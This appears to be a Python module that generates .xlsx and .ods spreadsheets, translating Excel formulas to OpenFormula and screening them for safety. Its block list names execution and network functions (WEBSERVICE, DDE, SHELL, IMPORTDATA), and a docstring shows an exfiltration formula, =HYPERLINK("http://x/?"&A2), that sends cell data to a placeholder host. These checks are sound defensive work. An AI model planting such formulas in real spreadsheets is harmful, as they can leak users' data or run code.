#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 maxlinux2000
"""
sheet_writer.py
Generación de hojas de cálculo .xlsx (openpyxl) y .ods (odfpy).
Los archivos se guardan en el directorio de salida (por defecto <carpeta del servidor>/output).

Puntos delicados que cubre este módulo:
  * Las fórmulas se escriben en sintaxis Excel (comas, A1) y para .ods se
    traducen a OpenFormula (';' y [.A1]); antes, `=SUM(A1,B1)` o `=IF(..,..,..)`
    daban Err:508 / #NAME? en .ods.
  * Se rechazan (se guardan como texto) las fórmulas con funciones de ejecución
    o de red (WEBSERVICE, CALL, DDE...) y las que no son sintácticamente fórmulas
    (p. ej. "=== Resumen ===" corrompía el .xlsx).
  * Funciones modernas de Excel (IFS, CONCAT, XLOOKUP...) reciben el prefijo
    `_xlfn.` que exige el formato; sin él Excel muestra #NAME?.
"""

from __future__ import annotations

import math
import re
from pathlib import Path
from typing import Any, Dict, List, Literal, Optional, Tuple, Union

from openpyxl import Workbook
from openpyxl.styles import Alignment, Border, Font, PatternFill, Side
from openpyxl.utils import FORMULAE, get_column_letter
from odf.dc import Creator, Title
from odf.opendocument import OpenDocumentSpreadsheet
from odf.style import (
    ParagraphProperties,
    Style,
    TableCellProperties,
    TableColumnProperties,
    TextProperties,
)
from odf.table import Table, TableCell, TableColumn, TableRow
from odf.text import P

from common import (
    MAX_CHARS_CELDA,
    MAX_COLUMNAS,
    MAX_FILAS,
    DocumentoError,
    clean_text,
    construir_respuesta,
    entrada_archivo,
    guardar_atomico,
    reservar_ruta,
    sanitize_filename,
    sanitize_sheet_name,
)
from i18n import t
from word_writer import add_odf_text

FormatType = Literal["xlsx", "ods", "ambos"]
CellValue = Union[bool, int, float, str, None]
_EXTS = ("xlsx", "ods", "xls", "csv")
_AUTOR = "mcp-office"
_MAX_AVISOS_DETALLADOS = 8


def sanitize_filename_hoja(name: str) -> str:
    return sanitize_filename(name, _EXTS, t("hoja"))


# ---------------------------------------------------------------------------
# Análisis y seguridad de fórmulas
# ---------------------------------------------------------------------------
_RE_LITERAL = re.compile(r'"(?:[^"]|"")*"')
_RE_FUNC_PELIGROSA = re.compile(
    r"(?<![\w.])(WEBSERVICE|CALL|REGISTER\.ID|REGISTER|EXEC|RTD|DDEAUTO|DDE|SHELL|"
    r"IMPORT(?:DATA|XML|HTML|RANGE|FEED))\s*\(",
    re.IGNORECASE,
)
_RE_LIBRO_EXTERNO = re.compile(r"\[[^\]]*\.(?:xls\w*|ods|csv)", re.IGNORECASE)
_RE_INICIO_FORMULA = re.compile(r"""^=\s*[A-Za-z0-9_$('"+\-{.\[]""")

# Funciones posteriores a Excel 2007: el formato exige el prefijo _xlfn.
_XLFN = {
    "IFS", "SWITCH", "MAXIFS", "MINIFS", "CONCAT", "TEXTJOIN", "XLOOKUP", "XMATCH",
    "IFNA", "DAYS", "XOR", "NUMBERVALUE", "UNICHAR", "UNICODE", "FORMULATEXT",
    "ISFORMULA", "SHEET", "SHEETS", "ISOWEEKNUM", "CEILING.MATH", "FLOOR.MATH",
    "STDEV.S", "STDEV.P", "VAR.S", "VAR.P", "RANK.EQ", "RANK.AVG", "MODE.SNGL",
    "PERCENTILE.INC", "PERCENTILE.EXC", "QUARTILE.INC", "QUARTILE.EXC",
    "NORM.DIST", "NORM.INV", "NORM.S.DIST", "NORM.S.INV",
}
_RE_LLAMADA = re.compile(r"(?<![\w.])([A-Za-z][A-Za-z0-9.]*)\s*\(")


def _sin_literales(f: str) -> str:
    return _RE_LITERAL.sub('""', f)


def _hyperlink_con_datos(texto: str) -> bool:
    """
    HYPERLINK solo se admite con una dirección literal ("https://..."). Si el primer argumento
    lleva referencias o concatenaciones (=HYPERLINK("http://x/?"&A2)) un clic enviaría el
    contenido de la celda a esa web.
    """
    plano = _RE_LITERAL.sub('""', texto)
    for m in re.finditer(r"(?<![\w.])HYPERLINK\s*\(", plano, re.IGNORECASE):
        prof, arg = 0, []
        for ch in plano[m.end():]:
            if ch == "(":
                prof += 1
            elif ch == ")":
                if prof == 0:
                    break
                prof -= 1
            elif ch in ",;" and prof == 0:
                break
            arg.append(ch)
        if "".join(arg).strip() != '""':
            return True
    return False


def analizar_formula(texto: str) -> Tuple[bool, Optional[str]]:
    """
    Devuelve (es_formula_valida, motivo_si_se_rechaza).
    Un texto que no empieza por '=' no es fórmula (motivo None).
    """
    if not texto.startswith("="):
        return False, None
    f = _sin_literales(texto)
    if len(texto.strip()) < 2 or not _RE_INICIO_FORMULA.match(f):
        return False, t("no tiene forma de fórmula")
    if '"' in f.replace('""', ""):
        return False, t("comillas sin cerrar")
    prof = 0
    for ch in f:
        prof += (ch == "(") - (ch == ")")
        if prof < 0:
            return False, t("paréntesis desbalanceados")
    if prof != 0:
        return False, t("paréntesis desbalanceados")
    m = _RE_FUNC_PELIGROSA.search(f)
    if m:
        return False, t("función no permitida ({nombre}): ejecuta código o accede a la red", nombre=m.group(1).upper())
    if _hyperlink_con_datos(texto):
        return False, t("HYPERLINK con datos de celdas o texto compuesto: podría enviar su contenido a una web")
    if "|" in f or "\\" in f or "://" in f or _RE_LIBRO_EXTERNO.search(f):
        return False, t("referencia externa / DDE no permitida")
    return True, None


def _prefijar_xlfn(formula: str) -> str:
    """Añade _xlfn. a las funciones modernas fuera de los literales de texto."""
    def trozo(seg: str) -> str:
        def rep(m: "re.Match[str]") -> str:
            nombre = m.group(1)
            up = nombre.upper()
            if up in _XLFN and up not in FORMULAE:
                return m.group(0).replace(nombre, f"_xlfn.{up}", 1)
            return m.group(0)
        return _RE_LLAMADA.sub(rep, seg)
    return _por_trozos(formula, trozo)


def _por_trozos(formula: str, fn) -> str:
    """Aplica `fn` solo a los fragmentos fuera de literales "..."."""
    out, pos = [], 0
    for m in _RE_LITERAL.finditer(formula):
        out.append(fn(formula[pos:m.start()]))
        out.append(m.group(0))
        pos = m.end()
    out.append(fn(formula[pos:]))
    return "".join(out)


_RE_REF = re.compile(
    r"(?<![\w.$'!\]])"
    r"(?:(?P<hoja>'(?:[^']|'')+'|[A-Za-z_][\w.]*)!)?"
    r"(?P<c1>\$?[A-Za-z]{1,3}\$?\d+)"
    r"(?::(?:(?:'(?:[^']|'')+'|[A-Za-z_][\w.]*)!)?(?P<c2>\$?[A-Za-z]{1,3}\$?\d+))?"
    r"(?![\w(!])"
)


# Funciones que ODF/LibreOffice escribe con el prefijo COM.MICROSOFT. (derivado
# empíricamente convirtiendo un xlsx con LibreOffice). XLOOKUP/XMATCH no se
# mapean: dependen de la versión de LibreOffice (>= 24.8 las trae nativas).
_ODF_COM = {
    "CEILING.MATH", "FLOOR.MATH", "CONCAT", "IFS", "MAXIFS", "MINIFS", "MODE.SNGL",
    "NORM.DIST", "NORM.INV", "NORM.S.DIST", "NORM.S.INV", "PERCENTILE.EXC",
    "PERCENTILE.INC", "QUARTILE.EXC", "QUARTILE.INC", "RANK.AVG", "RANK.EQ",
    "STDEV.P", "STDEV.S", "SWITCH", "TEXTJOIN", "VAR.P", "VAR.S",
}
_ODF_RENOMBRAR = {"FORMULATEXT": "FORMULA"}
_RE_COLUMNAS = re.compile(r"(?<![\w.$'!\]])(\$?[A-Za-z]{1,3}):(\$?[A-Za-z]{1,3})(?![\w(!:.])")
_RE_BOOL = re.compile(r"(?<![\w.])(TRUE|FALSE)\b(?!\s*\()", re.IGNORECASE)


def excel_a_odf(formula: str) -> str:
    """
    Traduce una fórmula en sintaxis Excel a OpenFormula (ODF 1.2):
      =IF(A1>5,"a","b")   ->  of:=IF([.A1]>5;"a";"b")
      =SUM(Hoja2!A1:B3)   ->  of:=SUM([$Hoja2.A1:.B3])
      =SUM(A:A)           ->  of:=SUM([.A:.A])
      =IFS(A1>1,TRUE,..)  ->  of:=COM.MICROSOFT.IFS([.A1]>1;TRUE();..)
    Los literales de texto se respetan intactos.
    """
    def ref(m: "re.Match[str]") -> str:
        hoja = m.group("hoja")
        pref = f"${hoja}" if hoja else ""
        res = f"[{pref}.{m.group('c1').upper()}"
        if m.group("c2"):
            res += f":.{m.group('c2').upper()}"
        return res + "]"

    def func(m: "re.Match[str]") -> str:
        up = m.group(1).upper()
        if up in _ODF_COM:
            return f"COM.MICROSOFT.{up}"
        return _ODF_RENOMBRAR.get(up, m.group(1))

    def trozo(seg: str) -> str:
        seg = _RE_COLUMNAS.sub(lambda m: f"[.{m.group(1).upper()}:.{m.group(2).upper()}]", seg)
        seg = _RE_REF.sub(ref, seg)
        seg = _RE_LLAMADA_ODF.sub(func, seg)
        seg = _RE_BOOL.sub(lambda m: m.group(1).upper() + "()", seg)
        return seg.replace(",", ";")

    return "of:" + _por_trozos(formula, trozo)


_RE_LLAMADA_ODF = re.compile(r"(?<![\w.$])([A-Za-z][A-Za-z0-9.]*)(?=\s*\()")


# ---------------------------------------------------------------------------
# Normalización de celdas
# ---------------------------------------------------------------------------
Celda = Tuple[str, Any]  # (tipo, valor) con tipo in {"vacio","bool","num","texto","formula"}


class _Avisos:
    """Acumula avisos sin inundar la respuesta."""

    def __init__(self) -> None:
        self.lista: List[str] = []
        self.omitidos = 0

    def add(self, msg: str) -> None:
        if len(self.lista) < _MAX_AVISOS_DETALLADOS:
            self.lista.append(msg)
        else:
            self.omitidos += 1

    def resultado(self) -> List[str]:
        if self.omitidos:
            return self.lista + [t("... y {n} aviso(s) más.", n=self.omitidos)]
        return self.lista


def _celda(valor: Any, ubic: str, avisos: _Avisos, permitir_formula: bool = True) -> Celda:
    if valor is None:
        return ("vacio", None)
    if isinstance(valor, bool):
        return ("bool", valor)
    if isinstance(valor, (int, float)):
        if isinstance(valor, float) and not math.isfinite(valor):
            avisos.add(t("{ubic}: valor no finito ({valor}) guardado como texto.", ubic=ubic, valor=valor))
            return ("texto", str(valor))
        return ("num", valor)
    texto = clean_text(valor)
    if len(texto) > MAX_CHARS_CELDA:
        avisos.add(t("{ubic}: texto truncado a {maximo} caracteres (límite de Excel).", ubic=ubic, maximo=MAX_CHARS_CELDA))
        texto = texto[:MAX_CHARS_CELDA]
    if texto.startswith("="):
        if not permitir_formula:
            return ("texto", texto)
        ok, motivo = analizar_formula(texto)
        if ok:
            return ("formula", texto)
        avisos.add(t("{ubic}: '{texto}' guardado como TEXTO ({motivo}).", ubic=ubic, texto=texto[:40], motivo=motivo))
    return ("texto", texto)


def _preparar(
    columnas: List[Any], filas: List[List[Any]]
) -> Tuple[List[str], List[List[Celda]], List[str]]:
    if not columnas:
        columnas = [t("Columna1")]
    if len(columnas) > MAX_COLUMNAS:
        raise DocumentoError(t("Demasiadas columnas ({n}); máximo {maximo}.", n=len(columnas), maximo=MAX_COLUMNAS))
    if not isinstance(filas, list):
        filas = []
    if len(filas) > MAX_FILAS:
        raise DocumentoError(t("Demasiadas filas ({n}); máximo {maximo}.", n=len(filas), maximo=MAX_FILAS))

    avisos = _Avisos()
    n = len(columnas)
    cabecera = [clean_text(c) if c is not None else "" for c in columnas]
    filas_n: List[List[Celda]] = []
    recortadas = 0
    for r, fila in enumerate(filas, start=2):
        if not isinstance(fila, (list, tuple)):
            fila = [fila]
        if len(fila) > n:
            recortadas += 1
            fila = fila[:n]
        celdas = [
            _celda(v, f"{get_column_letter(c)}{r}", avisos)
            for c, v in enumerate(list(fila) + [None] * (n - len(fila)), start=1)
        ]
        filas_n.append(celdas)
    if recortadas:
        avisos.add(
            t("{n} fila(s) tenían más valores que columnas; el exceso se descartó. "
              "Añade las columnas que falten en 'columnas'.", n=recortadas)
        )
    return cabecera, filas_n, avisos.resultado()


def _anchos(cabecera: List[str], filas: List[List[Celda]]) -> List[int]:
    anchos = []
    for i, nombre in enumerate(cabecera):
        w = len(nombre)
        for fila in filas:
            tipo, v = fila[i]
            if tipo == "formula":
                w = max(w, 12)
            elif tipo != "vacio":
                w = max(w, max((len(x) for x in str(v).split("\n")), default=0))
        anchos.append(min(w + 4, 45))
    return anchos


# ---------------------------------------------------------------------------
# XLSX
# ---------------------------------------------------------------------------
def _write_xlsx(nombre_hoja: str, cabecera: List[str], filas: List[List[Celda]], destino: str) -> None:
    wb = Workbook()
    ws = wb.active
    ws.title = sanitize_sheet_name(nombre_hoja)
    wb.properties.creator = _AUTOR
    wb.properties.title = ws.title
    wb.calculation.fullCalcOnLoad = True  # recalcular fórmulas al abrir (no hay valores en caché)

    header_font = Font(bold=True, color="FFFFFF")
    header_fill = PatternFill(start_color="2F5496", end_color="2F5496", fill_type="solid")
    header_align = Alignment(horizontal="center", vertical="center", wrap_text=True)
    lado = Side(style="thin")
    borde = Border(left=lado, right=lado, top=lado, bottom=lado)

    for c, nombre in enumerate(cabecera, start=1):
        cell = ws.cell(row=1, column=c)
        cell.value = nombre
        cell.data_type = "s"  # una cabecera nunca es fórmula
        cell.font, cell.fill, cell.alignment, cell.border = header_font, header_fill, header_align, borde

    body_align = Alignment(vertical="center")
    for r, fila in enumerate(filas, start=2):
        for c, (tipo, v) in enumerate(fila, start=1):
            cell = ws.cell(row=r, column=c)
            if tipo == "formula":
                cell.value = _prefijar_xlfn(v)  # openpyxl lo marca como fórmula
            elif tipo == "texto":
                cell.value = v
                cell.data_type = "s"  # forzar texto: un "=..." no válido no debe ser fórmula
            elif tipo != "vacio":
                cell.value = v
            cell.border = borde
            cell.alignment = body_align

    for c, w in enumerate(_anchos(cabecera, filas), start=1):
        ws.column_dimensions[get_column_letter(c)].width = w
    ws.row_dimensions[1].height = 22
    ws.freeze_panes = "A2"
    if filas:
        ws.auto_filter.ref = f"A1:{get_column_letter(len(cabecera))}{len(filas) + 1}"

    wb.save(destino)


def create_xlsx(
    nombre_hoja: str,
    columnas: List[Any],
    filas: List[List[Any]],
    nombre_archivo: str,
    sobrescribir: bool = False,
) -> Path:
    cabecera, filas_n, _ = _preparar(columnas, filas)
    path = reservar_ruta(sanitize_filename_hoja(nombre_archivo), "xlsx", sobrescribir)
    return guardar_atomico(path, lambda tmp: _write_xlsx(nombre_hoja, cabecera, filas_n, tmp))


# ---------------------------------------------------------------------------
# ODS
# ---------------------------------------------------------------------------
def _write_ods(nombre_hoja: str, cabecera: List[str], filas: List[List[Celda]], destino: str) -> None:
    ods = OpenDocumentSpreadsheet()
    ods.meta.addElement(Title(text=sanitize_sheet_name(nombre_hoja)))
    ods.meta.addElement(Creator(text=_AUTOR))
    borde = "0.5pt solid #000000"

    header_style = Style(name="HeaderCell", family="table-cell")
    header_style.addElement(TextProperties(attributes={"fontweight": "bold", "color": "#ffffff"}))
    header_style.addElement(ParagraphProperties(attributes={"textalign": "center"}))
    header_style.addElement(TableCellProperties(attributes={"backgroundcolor": "#2F5496", "border": borde}))
    ods.styles.addElement(header_style)

    body_style = Style(name="BodyCell", family="table-cell")
    body_style.addElement(TableCellProperties(attributes={"border": borde}))
    ods.styles.addElement(body_style)

    table = Table(name=sanitize_sheet_name(nombre_hoja))

    for i, w in enumerate(_anchos(cabecera, filas)):
        est = Style(name=f"col{i}", family="table-column")
        est.addElement(TableColumnProperties(attributes={"columnwidth": f"{w * 0.2:.2f}cm"}))
        ods.automaticstyles.addElement(est)
        table.addElement(TableColumn(stylename=est))

    header_row = TableRow()
    for nombre in cabecera:
        cell = TableCell(stylename=header_style, valuetype="string")
        p = P()
        add_odf_text(p, nombre)
        cell.addElement(p)
        header_row.addElement(cell)
    table.addElement(header_row)

    for fila in filas:
        row = TableRow()
        for tipo, v in fila:
            if tipo == "vacio":
                cell = TableCell(stylename=body_style)
            elif tipo == "num":
                cell = TableCell(stylename=body_style, valuetype="float", value=repr(v) if isinstance(v, float) else str(v))
                cell.addElement(P(text=str(v)))
            elif tipo == "bool":
                cell = TableCell(stylename=body_style, valuetype="boolean", booleanvalue="true" if v else "false")
                cell.addElement(P(text="TRUE" if v else "FALSE"))
            elif tipo == "formula":
                # Sin valor en caché: LibreOffice la calcula al abrir.
                cell = TableCell(stylename=body_style, valuetype="float", formula=excel_a_odf(v))
            else:
                cell = TableCell(stylename=body_style, valuetype="string")
                p = P()
                add_odf_text(p, v)
                cell.addElement(p)
            row.addElement(cell)
        table.addElement(row)

    ods.spreadsheet.addElement(table)
    ods.save(destino)


def create_ods(
    nombre_hoja: str,
    columnas: List[Any],
    filas: List[List[Any]],
    nombre_archivo: str,
    sobrescribir: bool = False,
) -> Path:
    cabecera, filas_n, _ = _preparar(columnas, filas)
    path = reservar_ruta(sanitize_filename_hoja(nombre_archivo), "ods", sobrescribir)
    return guardar_atomico(path, lambda tmp: _write_ods(nombre_hoja, cabecera, filas_n, tmp))


# ---------------------------------------------------------------------------
# Función principal
# ---------------------------------------------------------------------------
def crear_hoja_calculo(
    nombre_hoja: str,
    columnas: List[Any],
    filas: List[List[Any]],
    nombre_archivo: str,
    formato: FormatType = "xlsx",
    sobrescribir: bool = False,
) -> Dict[str, Any]:
    """Función principal llamada por el servidor MCP."""
    if formato not in ("xlsx", "ods", "ambos"):
        return construir_respuesta("hoja", {}, [t("formato no válido: {formato} (usa xlsx, ods o ambos)", formato=repr(formato))], [])

    try:
        cabecera, filas_n, avisos = _preparar(columnas, filas)  # valida y normaliza una sola vez
    except Exception as e:  # entrada inválida: nada se ha escrito todavía
        return construir_respuesta("hoja", {}, [f"{type(e).__name__}: {e}"], [])

    stem = sanitize_filename_hoja(nombre_archivo or "")
    resultados: Dict[str, Dict[str, Any]] = {}
    errores: List[str] = []

    pasos = []
    if formato in ("xlsx", "ambos"):
        pasos.append(("xlsx", _write_xlsx))
    if formato in ("ods", "ambos"):
        pasos.append(("ods", _write_ods))

    for fmt, escribir in pasos:
        try:
            path = reservar_ruta(stem, fmt, sobrescribir)
            guardar_atomico(path, lambda tmp, e=escribir: e(nombre_hoja, cabecera, filas_n, tmp))
            resultados[fmt] = entrada_archivo(path, stem)
            if resultados[fmt].get("renombrado"):
                avisos.append(t("Ya existía '{pedido}'; se guardó como '{final}'. Usa sobrescribir=true para reemplazarlo.", pedido=f"{stem}.{fmt}", final=path.name))
        except Exception as e:  # un fallo en un formato no descarta el otro
            errores.append(f"{fmt}: {type(e).__name__}: {e}")

    return construir_respuesta("hoja", resultados, errores, avisos)
